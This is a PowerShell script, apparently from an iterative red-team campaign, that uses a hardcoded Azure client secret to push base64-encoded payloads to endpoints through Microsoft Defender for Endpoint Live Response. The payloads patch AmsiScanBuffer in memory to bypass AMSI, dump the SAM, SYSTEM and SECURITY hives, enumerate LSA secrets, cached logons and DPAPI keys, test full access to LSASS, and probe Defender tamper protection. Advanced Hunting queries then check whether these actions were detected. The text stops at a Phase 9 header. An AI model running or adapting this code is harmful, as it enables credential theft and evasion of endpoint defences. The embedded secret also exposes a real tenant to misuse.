########################################################################
# ITER10-ITER9: Fix CRED/CONTEXT (AMSI bypass needed) + Expand Testing
# Targets: ws2 (Win10, primary), ws4 (Win11), fs1 (Server2022)
########################################################################

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$tenant = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$escapedSecret = [uri]::EscapeDataString($secret)
$tokenBody = "grant_type=client_credentials&client_id=$appId&client_secret=$escapedSecret&scope=https://securitycenter.onmicrosoft.com/windowsatpservice/.default"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$tenant/oauth2/v2.0/token" -Body $tokenBody -ContentType 'application/x-www-form-urlencoded'
$token = $tokenResp.access_token
$headers = @{ 'Authorization' = "Bearer $token" }
Write-Output "AUTH: OK"

$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'

$results = @{}
$startTime = Get-Date

function Log-Result($key, $status, $output) {
    $results[$key] = @{
        Status = $status
        Output = $output
        Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
    }
    Write-Output "  [$status] $key"
}

function Submit-LR($machineId, $scriptName, $args_val, $comment) {
    $commentVal = "iter9"
    if ($comment) { $commentVal = $comment }
    $cmd = @{
        type = 'RunScript'
        params = @(@{ key = 'ScriptName'; value = $scriptName })
    }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
            -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json'
        return @{ Success = $true; Response = $resp; Error = $null }
    } catch {
        $errBody = $null
        try {
            $stream = $_.Exception.Response.GetResponseStream()
            $reader = New-Object System.IO.StreamReader($stream)
            $errBody = $reader.ReadToEnd()
        } catch {}
        return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$errBody" }
    }
}

function Wait-LR($machineId, $actionId, $maxWait) {
    if (-not $maxWait) { $maxWait = 240 }
    $elapsed = 0
    while ($elapsed -lt $maxWait) {
        Start-Sleep -Seconds 5
        $elapsed += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $headers
            Write-Output "    Poll ${elapsed}s: $($status.status)"
            if ($status.status -in @('Succeeded','Failed','Cancelled','TimeOut')) {
                return $status
            }
        } catch {}
    }
    return $null
}

function Get-LROutput($machineId, $actionId) {
    try {
        $dlResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $headers
        $rawResp = Invoke-RestMethod -Uri $dlResp.value
        return $rawResp.script_output
    } catch {
        return "DOWNLOAD_ERR: $($_.Exception.Message)"
    }
}

function Run-Test($machine, $machineName, $testName, $b64Payload, $comment, $maxWait) {
    Write-Output "`n--- $testName on $machineName ---"
    $r = Submit-LR $machine 'st3_b64exec.ps1' $b64Payload $comment
    if ($r.Success) {
        Write-Output "  SUBMIT OK: id=$($r.Response.id)"
        $w = Wait-LR $machine $r.Response.id $maxWait
        if ($w -and $w.status -eq 'Succeeded') {
            $output = Get-LROutput $machine $r.Response.id
            Log-Result $testName "SUCCESS" $output
        } elseif ($w) {
            Log-Result $testName "FAILED" "Status=$($w.status)"
        } else {
            Log-Result $testName "TIMEOUT" "No completion in ${maxWait}s"
        }
    } else {
        Log-Result $testName "SUBMIT_FAIL" $r.Error
    }
    Start-Sleep -Seconds 10
}

########################################################################
# PHASE 0: SESSION CLEANUP
########################################################################
Write-Output "=== PHASE 0: SESSION CLEANUP ==="

foreach ($mid in @($ws2, $ws4, $fs1)) {
    $name = switch ($mid) { $ws2 {'ws2'} $ws4 {'ws4'} $fs1 {'fs1'} }
    Write-Output "  Checking $name..."
    try {
        $allActs = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$filter=machineId eq '$mid'&`$top=10&`$orderby=creationDateTimeUtc desc" -Headers $headers
        $activeActs = $allActs.value | Where-Object { $_.status -in @('InProgress','Pending') }
        Write-Output "    Total: $($allActs.value.Count), Active: $($activeActs.Count)"
        foreach ($a in $activeActs) {
            Write-Output "    CANCELLING: $($a.id)"
            try {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" `
                    -Headers $headers -Method POST -Body '{}' -ContentType 'application/json' | Out-Null
                Write-Output "    CANCELLED"
            } catch { Write-Output "    CANCEL_ERR: $($_.Exception.Message)" }
        }
    } catch { Write-Output "    ERR: $($_.Exception.Message)" }
}
Write-Output "  Waiting 15s..."
Start-Sleep -Seconds 15

########################################################################
# PHASE 1: CRED ACCESS WITH AMSI BYPASS (ws2 — Win10, RT=True)
# Root cause of iter8_fix truncation: Add-Type crashes without AMSI bypass
########################################################################
Write-Output "`n=== PHASE 1: CRED ACCESS WITH AMSI BYPASS (ws2) ==="

$credAmsiB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CRED_AMSI ==="

# AMSI BYPASS FIRST — required before Add-Type on Win10 with RT=True
$amsiCode = @"
using System;
using System.Runtime.InteropServices;
public class AB9 {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string n);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, uint s, uint np, out uint op);
}
"@
Add-Type -TypeDefinition $amsiCode
$lib = [AB9]::LoadLibrary("amsi.dll")
$addr = [AB9]::GetProcAddress($lib, "AmsiScanBuffer")
$op = 0
[AB9]::VirtualProtect($addr, [uint32]6, 0x40, [ref]$op) | Out-Null
$patch = [byte[]]@(0xB8,0x57,0x00,0x07,0x80,0xC3)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $addr, 6)
Write-Output "AMSI_BYPASSED=TRUE"

# Now safe to use Add-Type with P/Invoke
$lsCode = @"
using System;
using System.Runtime.InteropServices;
public class LS9 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint a, bool b, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $lsCode

# SAM/SYSTEM/SECURITY hive export
$td = "$env:TEMP\iter9hive"
New-Item $td -ItemType Directory -Force | Out-Null
$samRes = reg save HKLM\SAM "$td\SAM" /y 2>&1
$samOK = Test-Path "$td\SAM"
$samSz = if ($samOK) { (Get-Item "$td\SAM").Length } else { 0 }
$samBytes = if ($samOK) { [IO.File]::ReadAllBytes("$td\SAM") } else { @() }
$samHdr = if ($samOK) { ($samBytes[0..3] | ForEach-Object { [char]$_ }) -join '' } else { "N/A" }
Write-Output "SAM: OK=$samOK SIZE=$samSz HDR=$samHdr"

$sysRes = reg save HKLM\SYSTEM "$td\SYSTEM" /y 2>&1
$sysOK = Test-Path "$td\SYSTEM"
$sysSz = if ($sysOK) { (Get-Item "$td\SYSTEM").Length } else { 0 }
$sysBytes = if ($sysOK) { [IO.File]::ReadAllBytes("$td\SYSTEM") } else { @() }
$sysHdr = if ($sysOK) { ($sysBytes[0..3] | ForEach-Object { [char]$_ }) -join '' } else { "N/A" }
Write-Output "SYSTEM: OK=$sysOK SIZE=$sysSz HDR=$sysHdr"

$secRes = reg save HKLM\SECURITY "$td\SECURITY" /y 2>&1
$secOK = Test-Path "$td\SECURITY"
$secSz = if ($secOK) { (Get-Item "$td\SECURITY").Length } else { 0 }
$secBytes = if ($secOK) { [IO.File]::ReadAllBytes("$td\SECURITY") } else { @() }
$secHdr = if ($secOK) { ($secBytes[0..3] | ForEach-Object { [char]$_ }) -join '' } else { "N/A" }
Write-Output "SECURITY: OK=$secOK SIZE=$secSz HDR=$secHdr"

# Boot key
$bkOK = 0
foreach ($p in @('JD','Skew1','GBG','Data')) {
    try { Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$p" -ErrorAction Stop | Out-Null; $bkOK++ } catch {}
}
Write-Output "BOOTKEY=$bkOK/4"

# DPAPI master keys
$mkCount = (Get-ChildItem "C:\Windows\System32\Microsoft\Protect" -Recurse -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^[0-9a-f]{8}-' }).Count
Write-Output "DPAPI_MASTER_KEYS=$mkCount"

# Cached logons
$cached = 0
for ($i = 1; $i -le 20; $i++) {
    try {
        $v = Get-ItemProperty "HKLM:\SECURITY\Cache" -Name "NL`$$i" -ErrorAction Stop
        $b = $v."NL`$$i"
        if ($b -and ($b | Where-Object { $_ -ne 0 }).Count -gt 10) { $cached++ }
    } catch {}
}
Write-Output "CACHED_LOGONS=$cached"

# Token privileges
$privCount = (whoami /priv 2>&1 | Select-String "Enabled").Count
Write-Output "ENABLED_PRIVS=$privCount"

# LSASS PPL check + access
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
Write-Output "LSASS_PID=$($lsass.Id)"
$h = [LS9]::OpenProcess(0x1FFFFF, $false, $lsass.Id)
if ($h -ne [IntPtr]::Zero) {
    Write-Output "LSASS_FULL_ACCESS=YES"
    [LS9]::CloseHandle($h) | Out-Null
} else {
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    Write-Output "LSASS_FULL_ACCESS=NO err=$err"
}

# LSA Secrets enumeration
Write-Output "LSA_SECRETS:"
try {
    $lsaSubs = Get-ChildItem "HKLM:\SECURITY\Policy\Secrets" -ErrorAction Stop
    foreach ($s in $lsaSubs) {
        $name = $s.PSChildName
        $currSize = 0
        try {
            $cv = Get-ItemProperty "$($s.PSPath)\CurrVal" -Name "(Default)" -ErrorAction Stop
            $currSize = $cv."(Default)".Length
        } catch {}
        Write-Output "  $name CurrValSize=$currSize"
    }
} catch {
    Write-Output "  LSA_ACCESS_DENIED: $($_.Exception.Message)"
}

Remove-Item $td -Recurse -Force -ErrorAction SilentlyContinue
Write-Output "=== CRED_AMSI_DONE ==="
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($credAmsiB64))
Run-Test $ws2 "ws2" "CRED_AMSI_WS2" $b64 "iter9_cred_amsi" 240

########################################################################
# PHASE 2: CONTEXT WITH AMSI BYPASS (ws2)
########################################################################
Write-Output "`n=== PHASE 2: CONTEXT WITH AMSI BYPASS (ws2) ==="

$contextAmsiB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CONTEXT_AMSI ==="

# AMSI bypass
$ac = @"
using System;
using System.Runtime.InteropServices;
public class AB10 {
    [DllImport("kernel32.dll")] public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string n);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, uint s, uint np, out uint op);
}
"@
Add-Type -TypeDefinition $ac
$lib = [AB10]::LoadLibrary("amsi.dll")
$addr = [AB10]::GetProcAddress($lib, "AmsiScanBuffer")
$op = 0; [AB10]::VirtualProtect($addr, [uint32]6, 0x40, [ref]$op) | Out-Null
[System.Runtime.InteropServices.Marshal]::Copy([byte[]]@(0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $addr, 6)
Write-Output "AMSI_BYPASSED=TRUE"

# P/Invoke for PPL analysis
$pplCode = @"
using System;
using System.Runtime.InteropServices;
public class PPL9 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint a, bool b, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("ntdll.dll")]
    public static extern int NtQueryInformationProcess(IntPtr h, int c, ref long info, int len, ref int ret);
}
"@
Add-Type -TypeDefinition $pplCode

# Identity
whoami /all 2>&1 | Select-Object -First 15 | ForEach-Object { Write-Output "ID: $_" }

# Process chain
Write-Output "`nPROCESS_CHAIN:"
$cpid = $PID
for ($i = 0; $i -lt 5; $i++) {
    $p = Get-CimInstance Win32_Process -Filter "ProcessId=$cpid" -ErrorAction SilentlyContinue
    if (-not $p) { break }
    Write-Output "  L$i`: $($p.Name) PID=$($p.ProcessId) PPID=$($p.ParentProcessId)"
    $cpid = $p.ParentProcessId
}

# Language mode + policy
Write-Output "`nLANG_MODE=$($ExecutionContext.SessionState.LanguageMode)"
Write-Output "EXEC_POLICY=$(Get-ExecutionPolicy)"
Write-Output "PS_VERSION=$($PSVersionTable.PSVersion)"

# Network
Get-NetAdapter -ErrorAction SilentlyContinue | Where-Object Status -eq Up | ForEach-Object {
    $ips = (Get-NetIPAddress -InterfaceIndex $_.ifIndex -ErrorAction SilentlyContinue | Where-Object AddressFamily -eq IPv4).IPAddress
    Write-Output "NET: $($_.Name) MAC=$($_.MacAddress) IP=$ips"
}

# PPL analysis
Write-Output "`nPPL_ANALYSIS:"
$targets = @()
$targets += Get-CimInstance Win32_Process -Filter "Name='SenseIR.exe'" -ErrorAction SilentlyContinue | Select-Object -First 1 | ForEach-Object { @{name='SenseIR';pid=[int]$_.ProcessId} }
$targets += Get-CimInstance Win32_Process -Filter "Name='MsSense.exe'" -ErrorAction SilentlyContinue | Select-Object -First 1 | ForEach-Object { @{name='MsSense';pid=[int]$_.ProcessId} }
$targets += @{name='Self';pid=$PID}
$targets += Get-Process lsass -ErrorAction SilentlyContinue | ForEach-Object { @{name='LSASS';pid=$_.Id} }

foreach ($t in $targets) {
    if (-not $t -or -not $t.pid -or $t.pid -eq 0) { continue }
    $h = [PPL9]::OpenProcess(0x1000, $false, $t.pid)
    $pplHex = "NOHANDLE"
    if ($h -ne [IntPtr]::Zero) {
        $ppl = [long]0; $rl = [int]0
        [void][PPL9]::NtQueryInformationProcess($h, 61, [ref]$ppl, 8, [ref]$rl)
        $pplHex = "0x$($ppl.ToString('X2'))"
        [PPL9]::CloseHandle($h) | Out-Null
    }
    # Access rights
    $acc = @()
    foreach ($ar in @(@{n='QLIM';v=0x1000},@{n='VMRD';v=0x0010},@{n='ALL';v=0x1FFFFF})) {
        $ht = [PPL9]::OpenProcess($ar.v, $false, $t.pid)
        if ($ht -ne [IntPtr]::Zero) { $acc += "$($ar.n)=OK"; [PPL9]::CloseHandle($ht) | Out-Null }
        else { $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error(); $acc += "$($ar.n)=DENIED($err)" }
    }
    Write-Output "  $($t.name) PID=$($t.pid) PPL=$pplHex $($acc -join ', ')"
}

# SenseIR wrapper detection
Write-Output "`nWRAPPER:"
$myCmd = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID").CommandLine
$cmdTrunc = $myCmd.Substring(0, [Math]::Min($myCmd.Length, 300))
Write-Output "  CMDLINE=$cmdTrunc"

Write-Output "=== CONTEXT_AMSI_DONE ==="
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($contextAmsiB64))
Run-Test $ws2 "ws2" "CONTEXT_AMSI_WS2" $b64 "iter9_context_amsi" 240

########################################################################
# PHASE 3: DOWNLOADS DIR INVESTIGATION (ws2)
# DL_CANARY was False in iter8_fix — why?
########################################################################
Write-Output "`n=== PHASE 3: DOWNLOADS DIR INVESTIGATION ==="

$dlInvestB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== DL_INVEST ==="
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads"
$psoDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"

# Check directory existence and permissions
Write-Output "DL_EXISTS: $(Test-Path $dlDir)"
Write-Output "PSO_EXISTS: $(Test-Path $psoDir)"

if (Test-Path $dlDir) {
    # List ALL files in Downloads
    $dlFiles = Get-ChildItem $dlDir -ErrorAction SilentlyContinue
    Write-Output "DL_COUNT: $($dlFiles.Count)"
    foreach ($f in $dlFiles) {
        Write-Output "  DL: $($f.Name) SIZE=$($f.Length) MOD=$($f.LastWriteTime.ToString('yyyy-MM-dd HH:mm:ss'))"
    }

    # Get ACL
    $acl = Get-Acl $dlDir -ErrorAction SilentlyContinue
    Write-Output "DL_OWNER: $($acl.Owner)"
    foreach ($ace in $acl.Access | Select-Object -First 5) {
        Write-Output "  ACE: $($ace.IdentityReference) $($ace.FileSystemRights) $($ace.AccessControlType)"
    }

    # Try writing
    try {
        "DL_WRITE_TEST" | Out-File "$dlDir\iter9_dl_test.txt" -Force
        Write-Output "DL_WRITE: $(Test-Path "$dlDir\iter9_dl_test.txt")"
        Remove-Item "$dlDir\iter9_dl_test.txt" -Force -ErrorAction SilentlyContinue
    } catch {
        Write-Output "DL_WRITE: FAILED ($($_.Exception.Message))"
    }

    # Try via .NET
    try {
        [IO.File]::WriteAllText("$dlDir\iter9_dl_net.txt", "NET_WRITE_TEST")
        Write-Output "DL_NET_WRITE: $(Test-Path "$dlDir\iter9_dl_net.txt")"
        Remove-Item "$dlDir\iter9_dl_net.txt" -Force -ErrorAction SilentlyContinue
    } catch {
        Write-Output "DL_NET_WRITE: FAILED ($($_.Exception.Message))"
    }
}

# Check what's in the current session's Downloads script file
$myScript = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -ErrorAction SilentlyContinue).CommandLine
if ($myScript -match 'Downloads\\(PSScript_\{[^}]+\}\.ps1)') {
    $scriptName = $matches[1]
    Write-Output "MY_SCRIPT: $scriptName"
    $scriptPath = "$dlDir\$scriptName"
    if (Test-Path $scriptPath) {
        Write-Output "SCRIPT_SIZE: $((Get-Item $scriptPath).Length)"
    }
}

# Canary persistence check
Write-Output "`nCANARIES:"
$canaries = @()
$canaries += Get-ChildItem $psoDir -Filter "*canary*" -ErrorAction SilentlyContinue | ForEach-Object { @{Name=$_.Name;Dir='PSO';Size=$_.Length;Mod=$_.LastWriteTime} }
$canaries += Get-ChildItem $psoDir -Filter "*iter*" -ErrorAction SilentlyContinue | ForEach-Object { @{Name=$_.Name;Dir='PSO';Size=$_.Length;Mod=$_.LastWriteTime} }
$canaries += Get-ChildItem $dlDir -Filter "*canary*" -ErrorAction SilentlyContinue | ForEach-Object { @{Name=$_.Name;Dir='DL';Size=$_.Length;Mod=$_.LastWriteTime} }
foreach ($c in $canaries) { Write-Output "  $($c.Dir): $($c.Name) SIZE=$($c.Size) MOD=$($c.Mod)" }

Write-Output "=== DL_INVEST_DONE ==="
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($dlInvestB64))
Run-Test $ws2 "ws2" "DL_INVEST" $b64 "iter9_dl_invest" 120

########################################################################
# PHASE 4: CROSS-MACHINE CRED (fs1 — Server2022, no AMSI bypass needed)
########################################################################
Write-Output "`n=== PHASE 4: CROSS-MACHINE CRED (fs1) ==="

$credFs1B64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CRED_FS1 ==="
Write-Output "HOST=$env:COMPUTERNAME OS=$([System.Environment]::OSVersion.VersionString)"

# SAM/SYSTEM/SECURITY
$td = "$env:TEMP\iter9hive"
New-Item $td -ItemType Directory -Force | Out-Null

foreach ($hive in @('SAM','SYSTEM','SECURITY')) {
    $res = reg save "HKLM\$hive" "$td\$hive" /y 2>&1
    $ok = Test-Path "$td\$hive"
    $sz = if ($ok) { (Get-Item "$td\$hive").Length } else { 0 }
    $hdr = if ($ok) { $b = [IO.File]::ReadAllBytes("$td\$hive"); ($b[0..3] | ForEach-Object { [char]$_ }) -join '' } else { "N/A" }
    Write-Output "$hive`: OK=$ok SIZE=$sz HDR=$hdr"
}

# Boot key
$bk = 0
foreach ($p in @('JD','Skew1','GBG','Data')) {
    try { Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$p" -ErrorAction Stop | Out-Null; $bk++ } catch {}
}
Write-Output "BOOTKEY=$bk/4"

# LSA Secrets
Write-Output "LSA_SECRETS:"
try {
    $subs = Get-ChildItem "HKLM:\SECURITY\Policy\Secrets" -ErrorAction Stop
    foreach ($s in $subs) {
        $currSz = 0
        try { $cv = Get-ItemProperty "$($s.PSPath)\CurrVal" -Name "(Default)" -ErrorAction Stop; $currSz = $cv."(Default)".Length } catch {}
        Write-Output "  $($s.PSChildName) CurrVal=$currSz"
    }
} catch { Write-Output "  DENIED: $($_.Exception.Message)" }

# Cached logons
$cached = 0
for ($i = 1; $i -le 20; $i++) {
    try {
        $v = Get-ItemProperty "HKLM:\SECURITY\Cache" -Name "NL`$$i" -ErrorAction Stop
        $b = $v."NL`$$i"
        if ($b -and ($b | Where-Object { $_ -ne 0 }).Count -gt 10) { $cached++ }
    } catch {}
}
Write-Output "CACHED_LOGONS=$cached"

# Kerberos tickets
$klist = klist 2>&1
Write-Output "KERBEROS:"
$klist | Select-Object -First 10 | ForEach-Object { Write-Output "  KRB> $_" }

# LSASS PPL
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
$csCode = "using System; using System.Runtime.InteropServices; public class LS10 { [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int pid); [DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); }"
Add-Type -TypeDefinition $csCode -ErrorAction SilentlyContinue
$h = [LS10]::OpenProcess(0x1FFFFF, $false, $lsass.Id)
if ($h -ne [IntPtr]::Zero) {
    Write-Output "LSASS_ACCESS=FULL (PPL=NONE)"
    [LS10]::CloseHandle($h) | Out-Null
} else {
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    Write-Output "LSASS_ACCESS=DENIED err=$err"
}

# Domain info
$cs = Get-CimInstance Win32_ComputerSystem -ErrorAction SilentlyContinue
Write-Output "DOMAIN=$($cs.Domain) ROLE=$($cs.DomainRole)"

Remove-Item $td -Recurse -Force -ErrorAction SilentlyContinue
Write-Output "=== CRED_FS1_DONE ==="
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($credFs1B64))
Run-Test $fs1 "fs1" "CRED_FS1" $b64 "iter9_cred_fs1" 240

########################################################################
# PHASE 5: SENSEIR CRASH BEHAVIOR ANALYSIS (ws2)
# Test if Add-Type crash REALLY reports "Succeeded"
########################################################################
Write-Output "`n=== PHASE 5: CRASH BEHAVIOR ANALYSIS ==="

# Test A: Intentionally trigger AMSI crash (no bypass, use DllImport)
$crashTestB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== CRASH_TEST ==="
Write-Output "BEFORE_ADDTYPE=TRUE PID=$PID"
# This should crash on Win10 RT=True without AMSI bypass
$csCode = "using System; using System.Runtime.InteropServices; public class CRASH1 { [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int pid); }"
Add-Type -TypeDefinition $csCode -ErrorAction SilentlyContinue
Write-Output "AFTER_ADDTYPE=TRUE (AMSI did NOT crash — unexpected!)"
Write-Output "=== CRASH_TEST_DONE ==="
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($crashTestB64))
Run-Test $ws2 "ws2" "CRASH_TEST" $b64 "iter9_crash_test" 120

########################################################################
# PHASE 6: DEFENDER STATE COMPARISON (ws2 vs ws4)
########################################################################
Write-Output "`n=== PHASE 6: DEFENDER STATE ==="

$defStateB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== DEF_STATE ==="
Write-Output "HOST=$env:COMPUTERNAME"

$dp = Get-MpPreference -ErrorAction SilentlyContinue
Write-Output "RT=$(-not $dp.DisableRealtimeMonitoring)"
Write-Output "BM=$(-not $dp.DisableBehaviorMonitoring)"
Write-Output "IOAV=$(-not $dp.DisableIOAVProtection)"
Write-Output "ScriptScan=$(-not $dp.DisableScriptScanning)"

$cs = Get-MpComputerStatus -ErrorAction SilentlyContinue
Write-Output "AMEngineVer=$($cs.AMEngineVersion)"
Write-Output "AMProductVer=$($cs.AMProductVersion)"
Write-Output "AntivirusEnabled=$($cs.AntivirusEnabled)"
Write-Output "TamperProtection=$($cs.IsTamperProtected)"
Write-Output "RealTimeProtectionEnabled=$($cs.RealTimeProtectionEnabled)"
Write-Output "BehaviorMonitorEnabled=$($cs.BehaviorMonitorEnabled)"
Write-Output "OnAccessProtectionEnabled=$($cs.OnAccessProtectionEnabled)"
Write-Output "NISEnabled=$($cs.NISEnabled)"

# ASR rules
Write-Output "ASR_RULES:"
$asr = Get-MpPreference -ErrorAction SilentlyContinue
if ($asr.AttackSurfaceReductionRules_Ids) {
    for ($i = 0; $i -lt $asr.AttackSurfaceReductionRules_Ids.Count; $i++) {
        $mode = switch ($asr.AttackSurfaceReductionRules_Actions[$i]) { 0 {"Disabled"} 1 {"Block"} 2 {"Audit"} 6 {"Warn"} default {"Unknown"} }
        Write-Output "  $($asr.AttackSurfaceReductionRules_Ids[$i]) = $mode"
    }
}

# Exclusions (attack surface)
Write-Output "EXCLUSIONS:"
Write-Output "  Paths: $($dp.ExclusionPath -join ', ')"
Write-Output "  Extensions: $($dp.ExclusionExtension -join ', ')"
Write-Output "  Processes: $($dp.ExclusionProcess -join ', ')"

Write-Output "=== DEF_STATE_DONE ==="
'@

# Run on ws2
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($defStateB64))
Run-Test $ws2 "ws2" "DEF_STATE_WS2" $b64 "iter9_defstate_ws2" 120

# Run on ws4
Run-Test $ws4 "ws4" "DEF_STATE_WS4" $b64 "iter9_defstate_ws4" 120

########################################################################
# PHASE 7: TAMPER PROTECTION TEST (ws2 — TamperProtection=False!)
# If TamperProtection is False, can we modify Defender settings?
########################################################################
Write-Output "`n=== PHASE 7: TAMPER PROTECTION TEST ==="

$tamperTestB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== TAMPER_TEST ==="
Write-Output "HOST=$env:COMPUTERNAME"

# Check current state
$cs = Get-MpComputerStatus -ErrorAction SilentlyContinue
Write-Output "TAMPER_PROTECTED=$($cs.IsTamperProtected)"
Write-Output "RT_BEFORE=$($cs.RealTimeProtectionEnabled)"
Write-Output "BM_BEFORE=$($cs.BehaviorMonitorEnabled)"

# Try to add exclusion path (non-destructive test)
$testPath = "C:\iter9_tamper_test_exclusion"
try {
    Add-MpPreference -ExclusionPath $testPath -ErrorAction Stop
    Write-Output "ADD_EXCLUSION=SUCCESS (Tamper NOT protecting!)"
    # Remove it immediately
    Remove-MpPreference -ExclusionPath $testPath -ErrorAction SilentlyContinue
    Write-Output "REMOVE_EXCLUSION=SUCCESS"
} catch {
    Write-Output "ADD_EXCLUSION=FAILED ($($_.Exception.Message))"
}

# Try to read current exclusions
$pref = Get-MpPreference -ErrorAction SilentlyContinue
Write-Output "CURRENT_EXCLUSION_PATHS=$($pref.ExclusionPath -join '; ')"
Write-Output "CURRENT_EXCLUSION_EXT=$($pref.ExclusionExtension -join '; ')"
Write-Output "CURRENT_EXCLUSION_PROC=$($pref.ExclusionProcess -join '; ')"

Write-Output "=== TAMPER_TEST_DONE ==="
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($tamperTestB64))
Run-Test $ws2 "ws2" "TAMPER_TEST" $b64 "iter9_tamper" 120

########################################################################
# PHASE 8: ADVANCED HUNTING — ALERT CHECK + OUR ACTIVITY
########################################################################
Write-Output "`n=== PHASE 8: ADVANCED HUNTING ==="

$ahQueries = @(
    @{name='AH_ALERTS_24H'; query="DeviceAlertEvents | where Timestamp > ago(24h) | summarize AlertCount=count() by Title, Severity, DeviceName | order by Timestamp desc | take 30"},
    @{name='AH_OUR_PROCS'; query="DeviceProcessEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName == 'SenseIR.exe' or InitiatingProcessParentFileName == 'SenseIR.exe' | summarize n=count() by DeviceName, FileName | order by n desc | take 20"},
    @{name='AH_DETECTIONS'; query="DeviceEvents | where Timestamp > ago(2h) | where ActionType has 'AntivirusDetection' or ActionType has 'ExploitGuard' or ActionType has 'Asr' | project Timestamp, DeviceName, ActionType, FileName | take 20"},
    @{name='AH_TECHNIQUE_MAP'; query="DeviceEvents | where Timestamp > ago(2h) | where ActionType in ('NtAllocateVirtualMemoryApiCall','NtProtectVirtualMemoryApiCall','ReadProcessMemoryApiCall','DpapiAccessed','ProcessCreatedUsingWmiQuery','AntivirusDetection') | summarize n=count() by DeviceName, ActionType | order by n desc | take 30"},
    @{name='AH_AMSI_EVENTS'; query="DeviceEvents | where Timestamp > ago(2h) | where ActionType == 'AmsiDetection' or ActionType == 'AntivirusDetection' | project Timestamp, DeviceName, ActionType, FileName, AdditionalFields | take 20"}
)

foreach ($q in $ahQueries) {
    Write-Output "`n  Running $($q.name)..."
    try {
        $ahBody = @{ Query = $q.query } | ConvertTo-Json
        $ahResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $headers -Method POST -Body $ahBody -ContentType 'application/json'
        $rows = $ahResp.Results
        $output = "Rows=$($rows.Count)"
        foreach ($row in $rows | Select-Object -First 10) {
            $output += "`n$($row | ConvertTo-Json -Compress)"
        }
        Log-Result $q.name "SUCCESS" $output
    } catch {
        Log-Result $q.name "FAILED" $_.Exception.Message
    }
}

########################################################################
# PHASE 9: CROSS-MACHINE COMPARISON (ws4 Win11 — CRED WITH NO AMSI BYPASS)
